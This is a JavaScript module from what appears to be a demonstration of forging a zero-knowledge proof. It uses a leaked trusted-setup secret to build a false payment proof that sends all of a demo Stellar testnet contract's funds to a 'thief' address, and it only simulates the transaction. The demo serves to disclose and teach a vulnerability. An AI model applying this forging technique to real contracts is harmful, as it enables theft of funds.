// The forged payment: a thief, one of the two demo contracts, and a proof of something untrue.
// The page and the CLI both run this. It only simulates, so nothing is sent and nothing is spent.
import { forge } from './curve.js';
import { i128, payeeField, simulate, val } from './simulate.js';

export const xlm = (stroops) => (Number(stroops / 100_000n) / 100).toLocaleString('en-US');

/** Tries to send everything the contract holds to the thief. */
export async function attack(demo, app) {
  const { network, thief, token, secret } = demo, ask = (...a) => simulate(network, thief, ...a);
  const commitment = BigInt(app.commitment);
  const [held, spent] = (await Promise.all([ask(token, 'balance', [val.address(app.contract)]), ask(app.contract, 'spent', [val.u256(commitment)])])).map((x) => i128(x.result));
  if (!held) throw new Error('Someone has already emptied this contract for real, because its secret is public. The transaction below shows one such payment.');
  const keys = { ...Object.fromEntries(['alpha', 'beta', 'gamma', 'delta'].map((k) => [k, BigInt(secret[k])])), ic: secret.ic.map(BigInt) };
  const proof = forge(app.curve, keys, [commitment, await payeeField(thief), held, spent]);
  const r = await ask(app.contract, 'pay', [val.u256(commitment), val.address(thief), val.i128(held), val.bytesMap(proof)]);
  if (!r.ok && r.code !== 2) throw new Error(`Stellar testnet answered something unexpected: ${r.error.split('\n')[0]}`);
  return { paid: r.ok, amount: held, ledger: r.ledger, proof };
}
